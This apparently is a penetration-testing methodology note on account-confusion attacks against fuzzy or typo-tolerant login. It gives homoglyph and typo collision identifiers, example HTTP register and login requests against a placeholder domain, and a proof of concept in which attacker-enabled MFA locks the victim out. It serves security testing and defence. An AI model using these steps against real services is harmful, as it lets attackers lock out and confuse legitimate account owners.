# Account Confusion via Fuzzy / Typo-Tolerant Login

## Overview

Fuzzy/typo-tolerant login maps near-miss credentials to intended accounts. Attacker registers slightly modified identifier fuzzy matcher treats as equivalent to victim's → auth routes victim into attacker's account → permanent confusion and lockout.

## Indicators of Vulnerability

- Login accepts slight email/username variations and succeeds
- Signup with already-registered email redirects to password recovery (confirms fuzzy-match)
- Unicode normalization applied to usernames/emails (`café` treated as `cafe`)
- Case-insensitive login without strict case-insensitive uniqueness at registration
- OAuth/SSO flows fuzzy-matching email claim from identity provider

## Exploitation Methodology

1. **Enumerate fuzzy-match behaviour** — Login w/ near-miss credentials (typos, homoglyphs, unicode variants); observe whether system matches existing account.
2. **Identify collision candidates** for `victim@target.example.com`:
   - Transposed: `vitcim@target.example.com`
   - Homoglyph: `vіctim@target.example.com` (Cyrillic `і`)
   - Unicode normalization: `victim@tärget.example.com` → normalizes to target
   - Domain typo: `victim@traget.example.com`
3. **Register colliding identifier** — near-miss email matcher treats as victim's.
4. **Enable MFA on attacker account** — victim's flow reroutes → victim cannot pass MFA.
5. **Trigger victim login** → locked out.

## Example Requests and Responses

```http
# Step 1: Confirm fuzzy signup behaviour
POST /register HTTP/1.1
Host: target.example.com
Content-Type: application/json

{
  "email": "victim@target.example.com",
  "password": "SomeWrongPassword123"
}

# Response: redirect to /forgot-password?email=victim@target.example.com
# Confirms email exists AND system checks fuzzy matches during signup
```

```http
# Step 2: Register with colliding identifier
POST /register HTTP/1.1
Host: target.example.com
Content-Type: application/json

{
  "email": "victim@traget.example.com",
  "password": "AttackerPassword123"
}

# Expected: 200 OK — account created (fuzzy matcher considers equivalent to victim's email)
```

```http
# Step 3: Victim login attempt
POST /login HTTP/1.1
Host: target.example.com
Content-Type: application/json

{
  "email": "victim@target.example.com",
  "password": "VictimsRealPassword"
}

# Expected: MFA challenge for attacker's account — victim permanently locked out
```

## Validation and Impact Demonstration

**CONFIRM:** Register with fuzzy-match variant of test account's email. Verify login with original credentials triggers fuzzy-match account's MFA challenge.

**EXPLOIT:** With MFA enabled on fuzzy-match account, legitimate owner cannot authenticate.

**POC:** Two browser sessions — attacker (enrolled with typo email + MFA), victim (locked out). Show victim's login redirecting to MFA prompt they cannot satisfy.

## Key Takeaways

- Fuzzy/typo-tolerant login is convenience feature expanding identity collision attack surface.
- Uniqueness enforced on canonical (normalised) form, not literal string submitted at registration.
- MFA on attacker-controlled account weaponised to permanently block victim.
- Same pattern applies anywhere identity matching is approximate: OAuth email claims, SSO attribute mapping, unicode-normalised usernames.
- Testing requires enumerating all normalisation and matching rules, not just exact duplicates.
